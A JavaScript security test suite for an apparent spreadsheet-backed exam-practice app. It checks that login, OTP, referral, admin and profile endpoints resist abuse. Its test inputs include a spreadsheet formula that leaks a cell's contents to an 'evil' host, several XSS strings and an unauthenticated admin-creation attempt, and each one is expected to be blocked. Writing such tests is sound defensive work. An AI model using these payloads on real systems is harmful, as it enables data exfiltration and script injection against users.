const { call, ok, book, sent, cacheStore, done } = require('./backend-harness.cjs');
const clearCache = () => { for (const k of Object.keys(cacheStore)) delete cacheStore[k]; };
ok('diagnose boots & creates sheets', call({type:'diagnose'}).success);
book.AdminSettings.appendRow(['admin@cprecnepal.org.np','Super','Active','Admin','', "'secret99", new Date()]);
book.EmailVerifications.appendRow(['admin@cprecnepal.org.np','', 'Verified', '', '', 0, '', 'No','', 'Admin','Super','','','', '', '', '', '', 'ADMI1111', 0]);
book.EmailVerifications.appendRow(['Legacy@Gmail.com','', 'Verified', '', '', 0, '', 'No','', 'User','Leg','','','', '', '', '', '', 'LEGA2222', 0]);

// auth bypasses closed
ok('empty password rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'', method:'password'}).success);
ok('empty code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:''}).success);
ok('missing code param rejected', !call({type:'verifyCode', email:'legacy@gmail.com'}).success);
ok('whitespace code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'  '}).success);
clearCache();
ok('addAdminUser without token rejected', !call({type:'addAdminUser', email:'admin@cprecnepal.org.np', newEmail:'evil@x.com', role:'Admin', password:'hackhack'}).success);
ok('no admin row created by attacker', !book.AdminSettings.rows.some(r=>r[0]==='evil@x.com'));

let r = call({type:'verifyCode', email:' Admin@CPRECnepal.org.np ', code:'secret99', method:'password'});
ok('super admin password login (case/space-insensitive email)', r.success && r.role==='Admin', r);
const adminTok = r.token;

r = call({type:'registerUser', email:'Student@Gmail.com', ip:'=IMAGE("https://evil/?"&A2)', location:'<img src=x onerror=alert(1)>', referralCode:'admi1111'});
ok('register ok', r.success, r);
const pend = book.PendingRequests.rows[1];
ok('pending email normalised', pend[1]==='student@gmail.com', pend);
ok('formula injection neutralised', String(pend[2]).startsWith('=IMAGE'), pend[2]);
ok('duplicate register (case variant) blocked', !call({type:'registerUser', email:'STUDENT@gmail.com'}).success);
r = call({type:'approveUser', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'student@gmail.com'});
ok('approve ok + mail sent', r.success && sent.length===1, r);
ok('approval mail has signature', sent[0].o.htmlBody.includes('Warm Regards') && sent[0].plain.includes('Support Team'));
ok('referral credited at approval', Number(book.EmailVerifications.rows[1][19])===1, book.EmailVerifications.rows[1]);
const code = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('wrong code rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'000000'}).success);
r = call({type:'verifyCode', email:'STUDENT@gmail.com', code});
ok('right code accepted', r.success && r.email==='student@gmail.com', r);
const stuTok = r.token;
ok('code is one-time (replay rejected)', !call({type:'verifyCode', email:'student@gmail.com', code}).success);
clearCache();

book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1] = 123456;
for (let i=0;i<5;i++) call({type:'verifyCode', email:'student@gmail.com', code:String(100000+i)});
ok('locked after 5 failures', !call({type:'verifyCode', email:'student@gmail.com', code:'123456'}).success);
ok('guessed-at code burned', book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]==='');
clearCache();

r = call({type:'updateProfile', email:'student@gmail.com', token:stuTok, fullName:'=HYPERLINK("x")', phone:'0981234567', newPassword:'123456'});
ok('updateProfile ok', r.success, r);
const urow = book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com');
ok('name stored as text', urow[10]==='=HYPERLINK("x")', urow[10]);
ok('phone keeps leading zero', urow[16]==='0981234567', urow[16]);
r = call({type:'verifyCode', email:'student@gmail.com', code:'123456', method:'password'});
ok('all-digit password login works', r.success, r);
const stuTok2 = r.token;
ok('old token invalid after new login', !call({type:'getProfile', email:'student@gmail.com', token:stuTok}).success);
ok('getProfile ok', call({type:'getProfile', email:'Student@gmail.com', token:stuTok2}).success);

ok('saveScore without token rejected', !call({type:'saveScore', email:'student@gmail.com', score:'5', total:'5', percentage:'100'}).success);
ok('saveScore with token ok', call({type:'saveScore', email:'student@gmail.com', token:stuTok2, subject:'Pharmacy', score:'4', total:'5', percentage:'80'}).success);
r = call({type:'getHistory', email:'student@gmail.com', token:stuTok2});
ok('history returns own score', r.success && r.history.length===1 && r.history[0].score===4, r);

ok('applyReferral without token rejected', !call({type:'applyReferral', email:'student@gmail.com', code:'ADMI1111'}).success);
ok('second referral rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:'LEGA2222'}).success);
ok('empty referral code rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:''}).success);
// a fresh user can apply once (lowercase code accepted)
clearCache();
const legTok = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'legacy@gmail.com', role:'User', password:'legacypw'}) && call({type:'verifyCode', email:'legacy@gmail.com', code:'legacypw', method:'password'}).token;
r = call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'admi1111'});
ok('first referral applies (case-insensitive code)', r.success, r);
ok('self-referral blocked', !call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'LEGA2222'}).success);

r = call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'QUJD', mimeType:'x" onerror="alert(1)'});
ok('avatar mime forced to image/jpeg', r.success && r.url==='data:image/jpeg;base64,QUJD', r);
ok('avatar non-base64 rejected', !call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'"><script>', mimeType:'image/png'}).success);

r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'Staff@CPRECnepal.org.np', fullName:'Staff', role:'Admin', password:'staffpw1'});
ok('addAdminUser with token ok', r.success, r);
const srow = book.EmailVerifications.rows.find(x=>x[0]==='staff@cprecnepal.org.np');
ok('new admin row columns correct', srow && srow[5]===0 && srow[6]==='' && srow[9]==='Admin' && srow[14]==='staffpw1', srow);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'User', password:'staffpw2'});
ok('re-adding updates instead of duplicating', r.success && book.EmailVerifications.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1 && book.AdminSettings.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1, r);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw2'});
const st = call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'});
ok('admin (non-super) can log in', st.success && st.role==='Admin', st);
ok('non-super admin cannot add admins', !call({type:'addAdminUser', email:'staff@cprecnepal.org.np', token:st.token, newEmail:'x@y.com', password:'abcdef'}).success);
ok('admin endpoint works for staff admin', call({type:'getUsers', email:'staff@cprecnepal.org.np', token:st.token}).success);
ok('admin endpoint rejects student', !call({type:'getUsers', email:'student@gmail.com', token:stuTok2}).success);

book.MCQs.rows.length = 1;
r = call({type:'addMCQ', email:'admin@cprecnepal.org.np', token:adminTok, subject:'Pharmacy', college:'Set 1', qnumber:'1', question:'-ve charge carrier?', optionA:'+1', optionB:'-1', optionC:'0', optionD:'=2', answer:'B'});
ok('addMCQ ok', r.success, r);
r = call({type:'getMCQs'});
ok('MCQ text with leading - + = preserved', r.mcqs.length===1 && r.mcqs[0].q==='-ve charge carrier?' && r.mcqs[0].options.join('|')==='+1|-1|0|=2', r.mcqs);
ok('deleteMCQ ok', call({type:'deleteMCQ', email:'admin@cprecnepal.org.np', token:adminTok, qnumber:'1'}).success);

clearCache();
book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[3] = '';
r = call({type:'sendCode', email:'Student@gmail.com'});
ok('sendCode ok', r.success, r);
ok('sendCode throttled within 60s', !call({type:'sendCode', email:'student@gmail.com'}).success);
ok('sendCode unknown email', !call({type:'sendCode', email:'nobody@gmail.com'}).success);
const otp = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('OTP login', call({type:'verifyCode', email:'student@gmail.com', code:otp}).success);
ok('toggleBlock + blocked login refused', call({type:'toggleBlock', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'Student@gmail.com'}).success && !call({type:'verifyCode', email:'student@gmail.com', code:'123456', method:'password'}).success);
ok('unknown type handled', call({type:'nope'}).message==='Invalid Request');
done();
